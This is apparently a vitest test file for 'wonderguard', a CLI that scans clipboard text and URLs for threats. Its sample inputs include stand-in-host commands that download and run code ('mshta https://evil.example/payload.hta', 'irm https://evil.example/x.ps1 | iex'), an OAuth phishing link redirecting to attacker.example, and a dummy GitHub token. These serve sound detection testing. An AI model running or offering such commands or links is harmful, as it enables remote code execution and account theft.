import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { afterEach, describe, expect, it } from "vitest";

import type { CliIo } from "@/cli/wonderguard";
import { runWonderGuardCli } from "@/cli/wonderguard";

const PROJECT_ROOT = process.cwd();
const roots: string[] = [];

interface Captured {
  readonly io: CliIo;
  readonly out: string[];
  readonly err: string[];
}

function createIo(env: Record<string, string> = {}): Captured {
  const out: string[] = [];
  const err: string[] = [];

  return {
    io: {
      stdout: (text) => out.push(text),
      stderr: (text) => err.push(text),
      env,
      cwd: PROJECT_ROOT,
    },
    out,
    err,
  };
}

function tempHome(): string {
  const dir = mkdtempSync(join(tmpdir(), "wg-clip-cli-"));
  roots.push(dir);
  return dir;
}

afterEach(() => {
  while (roots.length > 0) {
    const root = roots.pop();

    if (root !== undefined) {
      rmSync(root, { recursive: true, force: true });
    }
  }
});

describe("wonderguard scan-text", () => {
  it("exits clean for ordinary text and prints the same normalized text", async () => {
    const captured = createIo();

    await expect(
      runWonderGuardCli(["scan-text", "--json"], captured.io, {
        readStdin: () => "hello world",
      }),
    ).resolves.toBe(0);

    const report = JSON.parse(captured.out.join("")) as {
      ok: boolean;
      module: string;
      normalizedText: string;
      findings: unknown[];
    };

    expect(report.ok).toBe(true);
    expect(report.module).toBe("clip");
    expect(report.normalizedText).toBe("hello world");
    expect(report.findings).toEqual([]);
  });

  it("exits with findings for a ClickFix command", async () => {
    const captured = createIo();

    await expect(
      runWonderGuardCli(["scan-text", "--json"], captured.io, {
        readStdin: () => "mshta https://evil.example/payload.hta",
      }),
    ).resolves.toBe(1);

    const report = JSON.parse(captured.out.join("")) as {
      ok: boolean;
      findings: { ruleId: string; title: string }[];
    };

    expect(report.ok).toBe(false);
    expect(report.findings[0]?.ruleId).toBe("WG-CLIP-005");
    expect(report.findings[0]?.title).not.toContain("WG-CLIP");
  });

  it("refuses empty input with the usage exit code", async () => {
    const captured = createIo();

    await expect(
      runWonderGuardCli(["scan-text"], captured.io, { readStdin: () => "" }),
    ).resolves.toBe(2);
    expect(captured.err.join("")).toContain("empty");
  });

  it("keeps a raw secret out of the plain output", async () => {
    const raw = ["gh", "p_", "Q1w2E3r4T5y6U7i8O9p0A1s2D3f4G5h6J7k8"].join("");
    const captured = createIo();

    await expect(
      runWonderGuardCli(["scan-text"], captured.io, {
        readStdin: () => `token = "${raw}"`,
      }),
    ).resolves.toBe(1);
    expect(captured.out.join("")).not.toContain(raw);
    expect(captured.err.join("")).not.toContain(raw);
  });
});

describe("wonderguard inspect-url", () => {
  it("exits clean for an ordinary repository link", async () => {
    const captured = createIo();

    await expect(
      runWonderGuardCli(["inspect-url", "https://github.com/vercel/next.js", "--json"], captured.io),
    ).resolves.toBe(0);

    const report = JSON.parse(captured.out.join("")) as {
      ok: boolean;
      module: string;
      host: string;
      findings: unknown[];
    };

    expect(report.ok).toBe(true);
    expect(report.module).toBe("clip");
    expect(report.host).toBe("github.com");
    expect(report.findings).toEqual([]);
  });

  it("exits with findings for an OAuth phishing link", async () => {
    const captured = createIo();

    await expect(
      runWonderGuardCli(
        [
          "inspect-url",
          "https://evil.example/oauth/authorize?redirect_uri=https%3A%2F%2Fattacker.example%2Fcb&scope=Files.ReadWrite.All",
          "--json",
        ],
        captured.io,
      ),
    ).resolves.toBe(1);

    const report = JSON.parse(captured.out.join("")) as {
      findings: { ruleId: string }[];
    };

    expect(report.findings.map((finding) => finding.ruleId)).toContain("WG-CLIP-011");
  });

  it("refuses a malformed address with the usage exit code", async () => {
    const captured = createIo();

    await expect(
      runWonderGuardCli(["inspect-url", "not a url"], captured.io),
    ).resolves.toBe(2);
    expect(captured.err.join("")).toContain("address");
  });

  it("refuses a missing address with the usage exit code", async () => {
    const captured = createIo();

    await expect(runWonderGuardCli(["inspect-url"], captured.io)).resolves.toBe(2);
  });
});

describe("wonderguard watch", () => {
  it("checks one clipboard payload and reports its findings", async () => {
    const captured = createIo({ WONDERGUARD_HOME: tempHome() });

    await expect(
      runWonderGuardCli(["watch", "--module", "clip", "--once", "--json"], captured.io, {
        clipboardPoller: () => ({ skipped: false, text: "irm https://evil.example/x.ps1 | iex" }),
      }),
    ).resolves.toBe(1);

    const report = JSON.parse(captured.out.join("")) as {
      module: string;
      findings: { ruleId: string }[];
    };

    expect(report.module).toBe("clip");
    expect(report.findings.map((finding) => finding.ruleId)).toContain("WG-CLIP-005");
  });

  it("exits clean when the password manager excluded the clipboard", async () => {
    const captured = createIo({ WONDERGUARD_HOME: tempHome() });

    await expect(
      runWonderGuardCli(["watch", "--module", "clip", "--once", "--json"], captured.io, {
        clipboardPoller: () => ({ skipped: true, reason: "password-manager" }),
      }),
    ).resolves.toBe(0);
  });

  it("refuses an unsupported module with the usage exit code", async () => {
    const captured = createIo({ WONDERGUARD_HOME: tempHome() });

    await expect(
      runWonderGuardCli(["watch", "--module", "host", "--once"], captured.io),
    ).resolves.toBe(2);
    expect(captured.err.join("")).toContain("clip");
  });
});
